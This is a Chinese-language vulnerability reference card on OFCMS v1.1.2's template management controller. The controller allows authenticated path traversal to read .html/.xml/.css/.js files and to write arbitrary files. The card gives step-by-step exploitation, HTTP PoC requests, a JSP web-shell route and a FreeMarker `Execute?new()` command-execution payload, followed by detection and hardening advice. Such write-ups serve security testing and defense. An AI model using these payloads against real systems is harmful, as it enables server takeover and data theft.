---
id: web-generic-file-inclusion-ofcms-template-read-write-path-traversal
title: OFCMS 后台模板管理路径穿越读写：getTemplates 读 html/xml/css/js，save 以 dirs/file_name/file_content 写任意路径文件
type: scenario
domain: web
path: web/generic/file-inclusion
technique: ofcms-template-controller-read-write-traversal
aliases:
- OFCMS 任意文件读写
- TemplateController getTemplates save
- dir up_dir 穿越读取
- dirs file_name 穿越写入
- 模板文件读写穿越
tags:
- java
- ofcms
- cms
- path-traversal
- arbitrary-file-read
- arbitrary-file-write
- template
- authenticated
cve: []
severity: high
confidence: high
affected_versions: OFCMS v1.1.2（原文导入版本，未给出受影响区间）
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V793
  verified_at: '2026-11-15T02:04:51+08:00'
  notes: 已对照原文与本地 61 图核对：TemplateController.getTemplates 的 dir/up_dir/res_path 拼接与 new File(SystemUtil.getSiteTemplatePath(), dir)（图22-24）、listFiles 仅允许 .html/.xml/.css/.js（图30）、file_name 与列表文件名相等才 readString（图33-34）、dir=../admin 列出后台页面（图36-37）；save 的 res_path/dirs/file_name/file_content 经 getRequest().getParameter 绕过过滤、仅还原 &lt;/&gt; 后 FileUtils.writeString（图39-41），file_name=../admin/1.xml&file_content=6666666 返回成功（图42）且同目录出现 1.jsp/1.xml（图43）均一致。读 web.xml 与写 JSP 为按穿越与文件权限的合理外推，原文未实测；受影响版本按原文导入源码 ofcms-V1.1.2 保留。
---

## 一句话结论

OFCMS 后台模板管理控制器同时存在读写两个路径穿越点：`getTemplates.html` 把 `dir`/`up_dir` 拼到站点模板/资源根后 `new File(root, dir)` 读取文件（限 `.html/.xml/.css/.js`），`save.json` 把 `dirs`/`file_name`/`file_content` 拼到同一根目录后 `FileUtils.writeString` 写文件（无扩展名过滤）；后台会话下可读取 `web.xml`、前端 JS 等文件，并可把任意内容写到进程有权限的路径（包括 Web 根下的 JSP 或 FreeMarker 模板）。

## 原理

- **共同的脆弱拼接**：两个方法都先用 `res_path` 选择基础目录（`res` 时用站点模板资源目录，否则站点模板目录），再把用户参数直接拼成相对路径后 `new File(root, dir)`。`new File(parent, child)` 只做字符串组合，不解析 `..`、不做 `getCanonicalPath()` 包含校验，文件系统打开时才解析，因此 `../` 可逃出模板根。
- **读接口（getTemplates）**：`dirName=getPara("dir")`、`upDirName=getPara("up_dir")`（默认 `/`）；`up_dir` 不为 `/` 时 `dir = up_dir + dir`，否则 `dir = dir`。`pathFile.listFiles(filter)` 只接受 `.html`、`.xml`、`.css`、`.js` 结尾的非目录文件，然后 `file_name` 必须与列表中的文件名完全相等才 `FileUtils.readString` 并渲染。因此是“受限扩展名的任意文件读取”：`dir=../admin` 可列后台页面，`../../web.xml`（按实际层级）可读 `WEB-INF/web.xml`。
- **写接口（save）**：`dirs` 直接拼到基础目录后，`file_name` 与 `file_content` 完全来自请求；代码特意用 `getRequest().getParameter("file_content")` 绕过 `getPara` 的 HTML 过滤，之后只把 `&lt;`/`&gt;` 还原为 `<`/`>`，没有其他过滤。`new File(pathFile, fileName)` + `FileUtils.writeString` 全程无扩展名限制、无路径规范化，可写 `.jsp`/`.ftl`/`.xml` 等任意文件。
- **为什么能升级为 RCE**：若 `dirs` 穿越到 Web 根，写入 JSP 可被容器解析；若写入站点 FreeMarker 模板并加入 `?new Execute` 表达式，模板渲染时执行命令。原文实测 `file_name=../admin/1.xml` 写入成功，并在同目录留下 `1.jsp`。
- **边界**：读接口受扩展名白名单限制，不能直接读 `.properties`/`.class`；写接口要求父目录已存在且进程可写；Web 容器若禁止模板/上传目录执行脚本，写 JSP 的影响降级为任意文件覆盖。

## 触发条件

- 攻击者持有 OFCMS 后台会话且可访问「模板设置 → 模板文件」（原文为 admin）。
- 目标为 OFCMS v1.1.2 或相同实现，`dir`/`up_dir`/`dirs`/`file_name` 未做路径规范化。
- 目标文件对应用进程可读；写目标父目录存在且可写。
- 写 JSP 路线要求目标路径位于 Web 根/可解析目录；写模板路线要求站点使用 FreeMarker 且允许 `?new()`。

## 利用步骤

1. 登录后台，打开「模板设置 → 模板文件」，抓取 `GET /admin/cms/template/getTemplates.html` 与 `POST /admin/cms/template/save.json`。
2. 读：把 `dir` 改为 `../admin` 列目录，再把 `file_name` 设为列表中的文件名读取内容；调整 `../` 层数读取 `WEB-INF/web.xml` 或 JS/HTML 中的接口与密钥线索。
3. 写：先以 `file_name=../admin/1.xml&file_content=6666666` 验证穿越写与成功响应 `{"msg":"处理成功!","code":"200","success":true}`。
4. 计算模板根到 Web 根的相对层级，把 `dirs`/`file_name` 指向 Web 根并写 `shell.jsp`，访问验证 JSP 解析。
5. 若无法写 Web 根，改写 FreeMarker 模板：`file_content` 加入 `<#assign value="freemarker.template.utility.Execute"?new()>${value("whoami")}`，访问对应页面触发命令执行。
6. 测试结束清理写入文件，恢复被覆盖的模板。

## PoC

```http
# 读：列后台目录并读取文件（仅 .html/.xml/.css/.js 可读）
GET /admin/cms/template/getTemplates.html?dir=../admin HTTP/1.1
Host: target:8081
Cookie: JSESSIONID=<admin-session>
```

```http
GET /admin/cms/template/getTemplates.html?dir=../admin&file_name=index.html HTTP/1.1
Host: target:8081
Cookie: JSESSIONID=<admin-session>
```

```http
# 写：路径穿越写入文件（原文实测写到 WEB-INF/page/admin/1.xml）
POST /admin/cms/template/save.json HTTP/1.1
Host: target:8081
Cookie: JSESSIONID=<admin-session>
Content-Type: application/x-www-form-urlencoded

file_name=../admin/1.xml&file_content=6666666
```

```text
成功响应：{"msg":"处理成功!","code":"200","success":true}
# 按模板根到 Web 根的层级调整 dirs/../ 与 file_name，可写 JSP 或 FreeMarker 模板
```

## 变体与关联

- 关联：同产品模板保存单独写卡曾按 file-inclusion 与 component 拆分评估，本卡按“同一控制器、同一路径处理缺陷”合并；同类 Java CMS 的模板控制器读/写/删三连见 [[web-generic-file-inclusion-jfinalcms-template-controller-traversal-read-write-delete]]，本卡是 OFCMS 的 `dir`/`up_dir` 读与 `dirs`/`file_name` 写。
- 关联：通用 Java `new File(root, path)` 路径穿越原理见 [[web-generic-file-inclusion-java-new-file-root-path-traversal-read]]；模板保存 + FreeMarker `?new Execute` 的 SSTI 链见 [[web-generic-ssti-mcms-template-save-freemarker-execute]]、[[web-java-component-halo-theme-savetpl-path-traversal-write]]。
- 变体：读接口的 `res_path=res` 可切到资源目录；`up_dir` 与 `dir` 分开传可组合不同层级；Windows 下用 `..\`。写接口可直接覆盖 `web.xml`、`classes` 下配置或计划任务脚本。
- 边界：读被扩展名白名单挡住 `.properties`/`.class`；写要求父目录存在；容器禁止脚本执行或应用进程无写权限时，影响降级。

## 检测与防御

- 检测：`getTemplates.html` 的 `dir`/`up_dir` 或 `save.json` 的 `dirs`/`file_name` 含 `..`、`/`、`\`、绝对路径或可执行扩展名；短时间连续请求不同目录；Web 目录出现新文件或模板被非计划修改；响应出现 `WEB-INF`/`web.xml` 内容。
- 防御：`dir`/`file_name` 白名单化，拼接后 `getCanonicalPath()` 校验仍在模板根内；禁止 `..`、绝对路径与路径分隔符；读接口扩展名白名单保留但仅作纵深；写接口强制模板扩展名白名单与内容审查。
- 加固：模板目录与 Web 可执行目录分离，Web 容器对模板/上传目录禁用脚本解析；后台模板管理加二次认证、操作审计与版本回滚；应用进程最小权限运行。
